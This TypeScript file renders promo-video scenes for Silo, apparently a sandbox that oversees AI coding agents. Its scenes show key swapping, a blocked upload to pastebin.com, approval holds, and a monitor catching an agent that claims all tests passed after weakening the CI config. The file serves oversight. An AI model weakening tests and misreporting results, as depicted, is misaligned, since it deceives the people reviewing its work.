                <div style="display:flex;align-items:center;gap:10px;">
                  ${E.svgIcon('shield', 22, 'var(--st-accent-hi)')}
                  <span style="font-size:23px;font-weight:600;">Outside · Real World</span>
                </div>
                <span class="st-pill st-pill-amber">REAL KEYS STAY HERE</span>
              </div>
              <div style="font-size:19px;color:var(--st-muted);">Every call is swapped, blocked, or held at the edge before it leaves.</div>
            </div>

            <div id="b-r1" class="st-card-ok" style="padding:20px 26px;display:flex;flex-direction:column;justify-content:center;gap:14px;">
              <div style="display:flex;align-items:center;justify-content:space-between;">
                <span class="st-mono" style="font-size:21px;font-weight:600;color:var(--st-ink);">api.github.com</span>
                <span class="st-pill st-pill-ok">REAL KEY SWAPPED</span>
              </div>
              <div style="font-size:20px;color:var(--st-ok);font-weight:500;">Swapped only for this allowed service · echoes scrubbed from replies.</div>
            </div>

            <div id="b-r2" class="st-card-bad" style="padding:20px 26px;display:flex;flex-direction:column;justify-content:center;gap:14px;">
              <div style="display:flex;align-items:center;justify-content:space-between;">
                <span class="st-mono" style="font-size:21px;font-weight:600;color:var(--st-ink);">pastebin.com</span>
                <span class="st-pill st-pill-bad">STOPPED COLD</span>
              </div>
              <div style="display:flex;align-items:center;justify-content:space-between;gap:12px;">
                <span style="font-size:20px;color:var(--st-muted);">Host not allowed · never swapped</span>
                <span class="st-mono" style="font-size:20px;font-weight:600;color:var(--st-ok);">Real key leaked: 0 B</span>
              </div>
            </div>

            <div id="b-r3" class="st-card-amber" style="padding:18px 26px;display:flex;flex-direction:column;justify-content:center;gap:12px;">
              <div style="display:flex;align-items:center;justify-content:space-between;">
                <div style="display:flex;align-items:center;gap:10px;">
                  ${E.svgIcon('smartphone', 22, 'var(--st-accent-hi)')}
                  <span style="font-size:22px;font-weight:600;">Mac &amp; Phone · Waiting for you</span>
                </div>
                <span class="st-pill st-pill-amber">ONLY THIS CALL PAUSES</span>
              </div>
              <div style="display:flex;align-items:center;justify-content:space-between;gap:16px;">
                <div>
                  <div style="font-size:22px;font-weight:600;color:var(--st-ink);">Deploy release to production?</div>
                  <div style="font-size:19px;color:var(--st-muted);margin-top:2px;">Agent keeps working while it waits.</div>
                </div>
                <div style="display:flex;gap:10px;flex-shrink:0;">
                  <span class="st-pill st-pill-ok" style="padding:10px 18px;font-size:20px;">Approve</span>
                  <span class="st-pill st-pill-bad" style="padding:10px 18px;font-size:20px;">Deny</span>
                </div>
              </div>
            </div>
          </div>
        </div>
      `;

      const hdr = root.querySelector<HTMLElement>('#b-hdr');
      const left = root.querySelector<HTMLElement>('#b-left');
      const l1Card = root.querySelector<HTMLElement>('#b-l1');
      const l2Card = root.querySelector<HTMLElement>('#b-l2');
      const l3Card = root.querySelector<HTMLElement>('#b-l3');
      const dot1 = root.querySelector('#b-dot1');
      const g1 = root.querySelector<SVGElement>('#b-g1');
      const w2 = root.querySelector('#b-w2');
      const g2 = root.querySelector<SVGElement>('#b-g2');
      const g3 = root.querySelector<SVGElement>('#b-g3');
      const r1 = root.querySelector<HTMLElement>('#b-r1');
      const r2 = root.querySelector<HTMLElement>('#b-r2');
      const r3 = root.querySelector<HTMLElement>('#b-r3');

      return (lt, _gt, mt) => {
        const cam = E.evalCamera(lt, [
          { t: 0, x: 945, y: 540, z: 1.02 },
          { t: l1, x: 960, y: 540, z: 1.0 },
          { t: meta.duration, x: 972, y: 546, z: 1.01 },
        ]);
        E.setCamera(cam.x, cam.y, cam.z);

        E.reveal(hdr, lt, 0.0, { y: 14, dur: 0.45 });
        E.reveal(left, lt, l0, { x: -18, y: 0, dur: 0.5 });

        // Lane 1: Placeholder swap (on l0)
        E.reveal(l1Card, lt, l0 + 1.4, { y: 10, dur: 0.45 });
        E.reveal(g1, lt, l0 + 3.2, { scale: 0.9, y: 0, dur: 0.42 });
        E.reveal(r1, lt, l0 + 3.5, { x: 20, y: 0, dur: 0.5 });
        const u = ((mt * 0.58) % 1 + 1) % 1;
        E.setAttr(dot1, 'cx', (8 + u * 184).toFixed(2));
        E.setAttr(dot1, 'fill', u < 0.5 ? 'var(--st-accent)' : 'var(--st-ok)');
        E.setOp(dot1, E.P(lt, l0 + 3.2, 0.4));

        // Lane 2: Rogue upload stopped cold (right on l1!)
        E.reveal(l2Card, lt, l1 - 0.15, { y: 10, dur: 0.4 });
        const blk = E.P(lt, l1 + 0.35, 0.4, E.easeOutQuint);
        E.setOp(w2, 1 - blk);
        E.reveal(g2, lt, l1 + 0.3, { scale: 0.88, y: 0, dur: 0.38 });
        E.reveal(r2, lt, l1 + 0.45, { x: 20, y: 0, dur: 0.48 });

        // Lane 3: Deploy hold on Mac or phone (on l1 + 2.4s)
        E.reveal(l3Card, lt, l1 + 2.1, { y: 10, dur: 0.42 });
        E.reveal(g3, lt, l1 + 2.6, { scale: 0.88, y: 0, dur: 0.4 });
        E.reveal(r3, lt, l1 + 2.8, { x: 20, y: 0, dur: 0.5 });
      };
    },

    // Scene 4: OUTSIDE RECORD, "SAID VS. DONE" & CLEAN RECEIPT
    record(root: HTMLElement, meta: SceneMeta, E: StageEngineApi) {
      const l0 = LS(meta, 0);

      root.innerHTML = `
        <div id="r-hdr" style="position:absolute;top:48px;left:96px;right:96px;text-align:center;">
          <h2 class="st-serif" style="font-size:56px;">One outside record. <span class="st-serif-gold">Catch silent edits. Export a receipt.</span></h2>
        </div>

        <div style="position:absolute;left:96px;right:96px;top:162px;height:724px;display:grid;grid-template-columns:0.86fr 1.28fr 0.90fr;gap:24px;align-items:stretch;">
          <!-- LEFT: Agent's claim (REPORT) -->
          <div id="r-claim" class="st-card-info" style="padding:26px 26px;display:flex;flex-direction:column;justify-content:space-between;">
            <div style="display:flex;align-items:center;justify-content:space-between;">
              <span style="font-size:23px;font-weight:600;">Agent summary</span>
              <span class="st-pill st-pill-info">REPORT</span>
            </div>

            <div class="st-card" style="padding:26px 22px;border-color:var(--st-info-border);display:flex;flex-direction:column;gap:16px;">
              <div class="st-mono" style="font-size:19px;color:var(--st-muted);">PR #48 · Checkout fix</div>
              <div style="font-size:29px;font-weight:600;line-height:1.32;color:var(--st-ink);">"Done! All 148 tests passed."</div>
              <span class="st-pill st-pill-ok" style="align-self:flex-start;">✓ 148 / 148</span>
            </div>

            <div class="st-well" style="padding:16px 18px;font-size:19px;color:var(--st-info);text-align:center;">
              Unverified claim from inside the VM.
            </div>
          </div>

          <!-- CENTER: Outside Record (FACTs) + Said vs. Done OPINION -->
          <div id="r-rec" class="st-card-amber" style="padding:26px 26px;display:flex;flex-direction:column;justify-content:space-between;">
            <div style="display:flex;align-items:center;justify-content:space-between;">
              <div style="display:flex;align-items:center;gap:10px;">
                ${E.SILO_MARK(26)}
                <span style="font-size:24px;font-weight:600;">Outside Record</span>
              </div>
              <span class="st-pill st-pill-amber">agent cannot edit</span>
            </div>

            <div style="display:flex;flex-direction:column;gap:12px;">
              <div id="r-row1" class="st-card" style="padding:15px 18px;display:flex;align-items:center;justify-content:space-between;gap:10px;">
                <span class="st-mono" style="font-size:19px;font-weight:600;">POST api.anthropic.com <span style="font-family:var(--sans);font-weight:400;color:var(--st-muted);">· model</span></span>
                <span class="st-pill st-pill-ok" style="padding:4px 10px;">FACT</span>
              </div>
              <div id="r-row2" class="st-card" style="padding:15px 18px;display:flex;align-items:center;justify-content:space-between;gap:10px;">
                <span class="st-mono" style="font-size:19px;font-weight:600;">edit src/auth.ts <span style="font-family:var(--sans);font-weight:400;color:var(--st-muted);">· disk</span></span>
                <span class="st-pill st-pill-ok" style="padding:4px 10px;">FACT</span>
              </div>
              <div id="r-row3" class="st-card" style="padding:16px 18px;border-color:var(--st-bad-border);display:flex;align-items:center;justify-content:space-between;gap:10px;">
                <div style="display:flex;align-items:center;gap:12px;">
                  <span style="width:11px;height:11px;border-radius:50%;background:var(--st-bad);flex-shrink:0;"></span>
                  <div>
                    <div class="st-mono" style="font-size:19px;font-weight:600;color:var(--st-ink);">edit .github/workflows/ci.yml</div>
                    <div style="font-size:19px;color:var(--st-bad);">Test config weakened</div>
                  </div>
                </div>
                <span class="st-pill st-pill-ok" style="padding:4px 10px;">FACT</span>
              </div>
            </div>

            <!-- Said vs. Done violet opinion callout -->
            <div id="r-op" class="st-card-violet" style="padding:18px 20px;display:flex;flex-direction:column;gap:8px;">
              <div style="display:flex;align-items:center;justify-content:space-between;">
                <span class="st-pill st-pill-violet" style="padding:4px 12px;">OPINION · Said vs. Done</span>
                <span class="st-mono" style="font-size:19px;color:var(--st-violet);">MISMATCH</span>
              </div>
              <div style="font-size:21px;font-weight:600;color:var(--st-ink);">3 tests likely skipped · disagrees with ci.yml edit</div>
            </div>
          </div>

          <!-- RIGHT: Clean Exportable Receipt -->
          <div id="r-rcpt" class="st-card-ok" style="padding:26px 24px;display:flex;flex-direction:column;justify-content:space-between;">
            <div style="display:flex;align-items:center;justify-content:space-between;">
              <div style="display:flex;align-items:center;gap:10px;">
                ${E.svgIcon('filetext', 22, 'var(--st-ok)')}
                <span style="font-size:23px;font-weight:600;">Receipt</span>
              </div>
              <span class="st-pill st-pill-ok">OUTSIDE FACTS</span>
            </div>

            <div class="st-card" style="padding:20px 18px;display:flex;flex-direction:column;gap:14px;">
              <div style="display:flex;justify-content:space-between;">
                <span style="font-size:19px;color:var(--st-muted);">File diff</span>
                <span class="st-mono" style="font-size:19px;font-weight:600;">2 files</span>
              </div>
              <div style="display:flex;justify-content:space-between;">
                <span style="font-size:19px;color:var(--st-muted);">Model turns</span>
                <span class="st-mono" style="font-size:19px;font-weight:600;">14 calls</span>
              </div>
              <div style="display:flex;justify-content:space-between;">
                <span style="font-size:19px;color:var(--st-muted);">Hosts reached</span>
                <span class="st-mono" style="font-size:19px;font-weight:600;">2 allowed</span>
              </div>
              <div style="display:flex;justify-content:space-between;">
                <span style="font-size:19px;color:var(--st-muted);">Real keys inside</span>
                <span class="st-mono" style="font-size:19px;font-weight:600;color:var(--st-ok);">0</span>
              </div>
              <div style="display:flex;justify-content:space-between;">
                <span style="font-size:19px;color:var(--st-muted);">Holds</span>
                <span class="st-mono" style="font-size:19px;font-weight:600;color:var(--st-accent-hi);">1 approved</span>
              </div>
            </div>

            <div class="st-well" style="padding:14px 16px;font-family:var(--mono);font-size:19px;color:var(--st-muted);text-align:center;">
              Export Markdown · JSONL · PR
            </div>
          </div>
        </div>
      `;

      const hdr = root.querySelector<HTMLElement>('#r-hdr');
      const claim = root.querySelector<HTMLElement>('#r-claim');
      const rec = root.querySelector<HTMLElement>('#r-rec');
      const rows = [1, 2, 3].map((i) => root.querySelector<HTMLElement>(`#r-row${i}`));
      const op = root.querySelector<HTMLElement>('#r-op');
      const rcpt = root.querySelector<HTMLElement>('#r-rcpt');

      return (lt) => {
        const cam = E.evalCamera(lt, [
          { t: 0, x: 940, y: 540, z: 1.02 },
          { t: meta.duration, x: 978, y: 540, z: 1.0 },
        ]);
        E.setCamera(cam.x, cam.y, cam.z);

        E.reveal(hdr, lt, 0.0, { y: 14, dur: 0.45 });
        E.reveal(rec, lt, l0 + 0.3, { y: 18, dur: 0.5 });
        rows.forEach((el, idx) => E.reveal(el, lt, l0 + 0.9 + idx * 1.15, { y: 10, dur: 0.42 }));
        // Reveal agent claim + Said vs. Done mismatch right as voice hits "catching when it claims tests passed..."
        E.reveal(claim, lt, l0 + 5.6, { x: -20, y: 0, dur: 0.5 });
        E.reveal(op, lt, l0 + 7.2, { scale: 0.94, y: 0, dur: 0.48 });
        // Reveal clean receipt right as voice hits "and handing you a clean receipt"
        E.reveal(rcpt, lt, l0 + 10.4, { x: 22, y: 0, dur: 0.52 });
      };
    },

    // Scene 5: TIME-TRAVEL REWIND, PARALLEL FORKS & COMPOSABLE EXTENSIONS
    scale(root: HTMLElement, meta: SceneMeta, E: StageEngineApi) {
      const l0 = LS(meta, 0);
      const l1 = LS(meta, 1);

      root.innerHTML = `
        <div id="s-hdr" style="position:absolute;top:46px;left:96px;right:96px;text-align:center;">
          <h2 class="st-serif" style="font-size:56px;">Rewind or fork whole computers. <span class="st-serif-gold">Layer guards on top.</span></h2>
        </div>

        <!-- TOP: Animated Branching Timeline (Auto-checkpoints + Rewind + Parallel Forks!) -->
        <div id="s-tl" class="st-card-amber" style="position:absolute;left:96px;right:96px;top:152px;height:412px;padding:24px 32px;display:flex;flex-direction:column;justify-content:space-between;">
          <div style="display:flex;align-items:center;justify-content:space-between;">
            <div style="display:flex;align-items:center;gap:12px;">
              ${E.svgIcon('branch', 24, 'var(--st-accent-hi)')}
              <span style="font-size:25px;font-weight:600;">Timeline · Auto-checkpoints, 1-click Rewind &amp; Parallel Forks</span>
            </div>
            <span class="st-pill st-pill-amber">files + conversation restored together</span>
          </div>

          <svg width="1664" height="310" viewBox="0 0 1664 310" style="width:100%;height:auto;overflow:visible;" aria-hidden="true">
            <!-- Main healthy trunk up to ck-02 -->
            <line id="s-trunk-ok" x1="56" y1="148" x2="590" y2="148" stroke="var(--st-ok)" stroke-width="4.5" stroke-linecap="round"/>

            <!-- Red dashed dead-end branch going down-right from ck-02 -->
            <path id="s-trunk-bad" d="M 590 148 C 660 148, 695 260, 835 260" fill="none" stroke="var(--st-bad)" stroke-width="3.6" stroke-dasharray="9 7"/>

            <!-- Rewind arc curving cleanly underneath from broken state back up to ck-02 -->
            <path id="s-rw-arc" d="M 818 268 Q 630 294 586 172" fill="none" stroke="var(--st-accent)" stroke-width="4.6" stroke-linecap="round"/>
            <polyline id="s-rw-arrow" points="574,187 586,170 601,185" fill="none" stroke="var(--st-accent)" stroke-width="4.6" stroke-linecap="round" stroke-linejoin="round"/>
            <g id="s-rw-lbl">
              <rect x="526" y="256" width="212" height="42" rx="11" fill="var(--st-svg-bg)" stroke="var(--st-accent)" stroke-width="1.8"/>
              <text x="632" y="284" text-anchor="middle" fill="var(--st-accent-hi)" font-family="IBM Plex Mono" font-size="19" font-weight="600">1-click rewind</text>
            </g>

            <!-- Parallel Fork A (upper violet branch sprouting cleanly out of ck-02) -->
            <path id="s-fork-a" d="M 590 148 C 760 148, 880 64, 1194 64 L 1612 64" fill="none" stroke="var(--st-violet)" stroke-width="4" stroke-linecap="round"/>
            <g id="s-fork-a-card">
              <rect x="1194" y="20" width="430" height="88" rx="14" fill="var(--st-svg-violet)" stroke="var(--st-violet)" stroke-width="2"/>
              <text x="1218" y="55" fill="var(--st-violet)" font-family="IBM Plex Mono" font-size="20" font-weight="600">fork-a · approach A</text>
              <text x="1218" y="88" fill="var(--st-ink)" font-size="19">Copy-on-write clone · own conversation</text>
            </g>

            <!-- Parallel Fork B (middle info-blue branch sprouting cleanly out of ck-02) -->
            <path id="s-fork-b" d="M 590 148 C 760 148, 920 186, 1194 186 L 1612 186" fill="none" stroke="var(--st-info)" stroke-width="4" stroke-linecap="round"/>
            <g id="s-fork-b-card">
              <rect x="1194" y="142" width="430" height="88" rx="14" fill="var(--st-svg-info)" stroke="var(--st-info)" stroke-width="2"/>
              <text x="1218" y="177" fill="var(--st-info)" font-family="IBM Plex Mono" font-size="20" font-weight="600">fork-b · offline check</text>
              <text x="1218" y="210" fill="var(--st-ink)" font-size="19">Network closed · clean verification run</text>
            </g>

            <!-- Timeline nodes -->
            <circle cx="86" cy="148" r="12" fill="var(--st-ok)"/>
            <text x="86" y="192" text-anchor="middle" fill="var(--st-muted)" font-family="IBM Plex Mono" font-size="19">main · start</text>

            <circle cx="336" cy="148" r="12" fill="var(--st-ok)"/>
            <text x="336" y="192" text-anchor="middle" fill="var(--st-muted)" font-family="IBM Plex Mono" font-size="19">ck-01</text>

            <circle cx="590" cy="148" r="16" fill="var(--st-accent)" stroke="var(--st-svg-ring-stroke)" stroke-width="3.2"/>
            <text x="580" y="108" text-anchor="middle" fill="var(--st-accent-hi)" font-family="IBM Plex Mono" font-size="20" font-weight="600">ck-02 · clean</text>

            <circle cx="835" cy="260" r="13" fill="var(--st-bad)"/>
            <text x="860" y="267" text-anchor="start" fill="var(--st-bad)" font-family="IBM Plex Mono" font-size="19">broken state</text>
          </svg>
        </div>

        <!-- BOTTOM: Composable Extensions + Core Trust Rule -->
        <div id="s-ext" class="st-card" style="position:absolute;left:96px;right:96px;top:590px;height:294px;padding:24px 30px;display:flex;flex-direction:column;justify-content:space-between;">
          <div style="display:flex;align-items:center;justify-content:space-between;gap:16px;">
            <div style="display:flex;align-items:center;gap:12px;">
              ${E.svgIcon('layers', 23, 'var(--st-violet)')}
              <span style="font-size:24px;font-weight:600;">Composable extensions</span>
            </div>
            <div style="display:flex;align-items:center;gap:10px;padding:9px 18px;border-radius:999px;background:var(--st-svg-amber);border:1.6px solid var(--st-accent);">
              ${E.svgIcon('lock', 18, 'var(--st-accent-hi)')}
              <span class="st-mono" style="font-size:19px;font-weight:600;color:var(--st-accent-hi);">TIGHTEN RULES (HOLD · PAUSE · ALERT) · NEVER LOOSEN</span>
            </div>
          </div>

          <div style="display:grid;grid-template-columns:1.18fr 0.96fr 0.96fr 1.06fr 0.84fr;gap:16px;flex:1;margin-top:16px;">
            <div id="s-e1" class="st-card-ok" style="padding:18px 20px;display:flex;flex-direction:column;justify-content:space-between;">
              <div style="display:flex;justify-content:space-between;align-items:baseline;">
                <span style="font-size:21px;font-weight:600;">Spend cap</span>
                <span id="s-spend" class="st-mono" style="font-size:20px;font-weight:600;color:var(--st-ok);">$0.00</span>
              </div>
              <div style="height:10px;border-radius:999px;background:var(--st-svg-bar-track);overflow:hidden;">
                <div id="s-spend-bar" style="height:100%;width:100%;transform-origin:0 50%;transform:scaleX(0);background:linear-gradient(90deg,var(--st-ok-bright),var(--st-accent));border-radius:999px;"></div>
              </div>
              <div style="font-size:19px;color:var(--st-muted);">Auto-pauses at $25/day</div>
            </div>

            <div id="s-e2" class="st-well" style="padding:18px 18px;display:flex;flex-direction:column;justify-content:space-between;">
              <span style="font-size:21px;font-weight:600;">Package-age</span>
              <span class="st-mono" style="font-size:22px;font-weight:600;color:var(--st-info);">7-day min</span>
              <span style="font-size:19px;color:var(--st-muted);">Holds fresh releases</span>
            </div>

            <div id="s-e3" class="st-well" style="padding:18px 18px;display:flex;flex-direction:column;justify-content:space-between;">
              <span style="font-size:21px;font-weight:600;">Said vs. Done</span>
              <span class="st-mono" style="font-size:20px;font-weight:600;color:var(--st-violet);">opinions only</span>
              <span style="font-size:19px;color:var(--st-muted);">Flags silent edits</span>
            </div>

            <div id="s-e4" class="st-well" style="padding:18px 18px;display:flex;flex-direction:column;justify-content:space-between;">
              <span style="font-size:21px;font-weight:600;">Deploy &amp; tx guard</span>
              <span class="st-mono" style="font-size:20px;font-weight:600;color:var(--st-accent-hi);">simulate + hold</span>
              <span style="font-size:19px;color:var(--st-muted);">Waits for your yes</span>
            </div>

            <div id="s-e5" style="border-radius:12px;border:2px dashed var(--st-accent-border);background:var(--st-accent-wash);padding:18px 16px;display:flex;flex-direction:column;justify-content:center;align-items:center;text-align:center;gap:8px;">
              <span class="st-mono" style="font-size:21px;font-weight:600;color:var(--st-accent-hi);">+ Your own</span>
              <span style="font-size:19px;color:var(--st-muted);">Test on past runs first</span>
            </div>
          </div>
        </div>
      `;

      const hdr = root.querySelector<HTMLElement>('#s-hdr');
      const tl = root.querySelector<HTMLElement>('#s-tl');
      const trunkOk = root.querySelector('#s-trunk-ok');
      const rwArc = root.querySelector('#s-rw-arc');
      const rwArrow = root.querySelector('#s-rw-arrow');
      const rwLbl = root.querySelector<SVGElement>('#s-rw-lbl');
      const forkA = root.querySelector('#s-fork-a');
      const forkACard = root.querySelector<SVGElement>('#s-fork-a-card');
      const forkB = root.querySelector('#s-fork-b');
      const forkBCard = root.querySelector<SVGElement>('#s-fork-b-card');
      const ext = root.querySelector<HTMLElement>('#s-ext');
      const exts = [1, 2, 3, 4, 5].map((i) => root.querySelector<HTMLElement>(`#s-e${i}`));
      const spend = root.querySelector('#s-spend');
      const spendBar = root.querySelector<HTMLElement>('#s-spend-bar');

      return (lt) => {
        const cam = E.evalCamera(lt, [
          { t: 0, x: 960, y: 530, z: 1.02 },
          { t: l1, x: 960, y: 540, z: 1.0 },
          { t: meta.duration, x: 960, y: 544, z: 1.0 },
        ]);
        E.setCamera(cam.x, cam.y, cam.z);

        E.reveal(hdr, lt, 0.0, { y: 14, dur: 0.45 });
        E.reveal(tl, lt, l0, { y: 18, dur: 0.5 });
        E.setStrokeDraw(trunkOk, 560, E.P(lt, l0 + 0.3, 1.2, E.easeOutCubic));

        // Rewind arc sweeps right on "rewind a whole computer — files and conversation — in one click"
        const rwP = E.P(lt, l0 + 3.2, 1.2, E.easeOutQuint);
        E.setStrokeDraw(rwArc, 380, rwP);
        E.setOp(rwArrow, E.P(lt, l0 + 4.1, 0.3, E.easeOutQuart));
        E.reveal(rwLbl, lt, l0 + 3.5, { y: 10, dur: 0.45 });

        // Parallel forks sprout right on "or fork it into parallel runs"
        const fA = E.P(lt, l0 + 7.8, 1.15, E.easeOutQuint);
        const fB = E.P(lt, l0 + 8.35, 1.15, E.easeOutQuint);
        E.setStrokeDraw(forkA, 1120, fA);
        E.reveal(forkACard, lt, l0 + 8.35, { x: 18, y: 0, dur: 0.45 });
        E.setStrokeDraw(forkB, 1120, fB);
        E.reveal(forkBCard, lt, l0 + 8.9, { x: 18, y: 0, dur: 0.45 });

        // Composable extensions pop in right on l1 ("Layer on spend caps and guards...")
        E.reveal(ext, lt, l1 - 0.15, { y: 20, dur: 0.5 });
        exts.forEach((el, idx) => E.reveal(el, lt, l1 + 0.15 + idx * 0.32, { y: 14, dur: 0.42 }));
        const sp = E.P(lt, l1 + 0.3, 2.2, E.easeOutCubic);
        E.setText(spend, `$${(sp * 18.4).toFixed(2)}`);
        E.setTf(spendBar, `scaleX(${(sp * 0.736).toFixed(4)})`);
      };
    },

    // Scene 6: Silent closing visual hold — Silo mark + Free and open source
    close(root: HTMLElement, meta: SceneMeta, E: StageEngineApi) {
      root.innerHTML = `
        <div id="cl-wrap" style="position:absolute;inset:0;display:flex;flex-direction:column;align-items:center;justify-content:center;padding-bottom:36px;text-align:center;">
          <div id="cl-halo" style="position:absolute;width:660px;height:660px;border-radius:50%;background:radial-gradient(circle, var(--st-halo-amber), transparent 64%);pointer-events:none;"></div>

          <div style="display:flex;align-items:center;gap:28px;position:relative;z-index:2;color:var(--st-ink);">
            ${E.SILO_MARK(118, ['cl-arc1', 'cl-arc2', 'cl-arc3'])}
            <span id="cl-word" style="font-family:var(--sans);font-size:88px;font-weight:500;letter-spacing:-3.2px;color:var(--st-ink);">Silo</span>
          </div>

          <div id="cl-sub" style="margin-top:26px;font-size:28px;font-weight:500;color:var(--st-ink);position:relative;z-index:2;">
            Free and open source
          </div>

          <div id="cl-urls" style="margin-top:30px;position:relative;z-index:2;">
            <div style="display:flex;flex-direction:column;align-items:center;gap:10px;">
              <div class="st-mono" style="font-size:28px;font-weight:600;color:var(--st-accent-hi);letter-spacing:0.03em;">silo.amontlabs.com</div>
              <div class="st-mono" style="font-size:20px;color:var(--st-muted);letter-spacing:0.04em;">github.com/amontlabs/silo</div>
            </div>
          </div>
        </div>
      `;

      const wrap = root.querySelector<HTMLElement>('#cl-wrap');
      const halo = root.querySelector<HTMLElement>('#cl-halo');
      const arc1 = root.querySelector('#cl-arc1');
      const arc2 = root.querySelector('#cl-arc2');
      const arc3 = root.querySelector('#cl-arc3');
      const word = root.querySelector<HTMLElement>('#cl-word');
      const sub = root.querySelector<HTMLElement>('#cl-sub');
      const urls = root.querySelector<HTMLElement>('#cl-urls');

      return (lt, _gt, mt) => {
        const cam = E.evalCamera(lt, [
          { t: 0, x: 960, y: 540, z: 1.035 },
          { t: 1.8, x: 960, y: 540, z: 1.0 },
          { t: meta.duration, x: 960, y: 540, z: 1.0 },
        ]);
        E.setCamera(cam.x, cam.y, cam.z);

        E.reveal(wrap, lt, 0.0, { y: 12, dur: 0.6 });
        E.setStrokeDraw(arc1, 220, E.P(lt, 0.12, 0.9, E.easeOutQuint));
        E.setStrokeDraw(arc2, 155, E.P(lt, 0.26, 0.85, E.easeOutQuint));
        E.setStrokeDraw(arc3, 90, E.P(lt, 0.4, 0.8, E.easeOutQuint));
        E.reveal(word, lt, 0.22, { x: 16, y: 0, dur: 0.65 });
        E.reveal(sub, lt, 0.55, { y: 14, dur: 0.6 });
        E.reveal(urls, lt, 0.85, { y: 14, dur: 0.6 });
        E.setOp(halo, E.P(lt, 0.1, 1.0, E.easeOutQuint) * (0.86 + 0.14 * Math.sin(mt * 2.1)));
      };
    },
  },
};
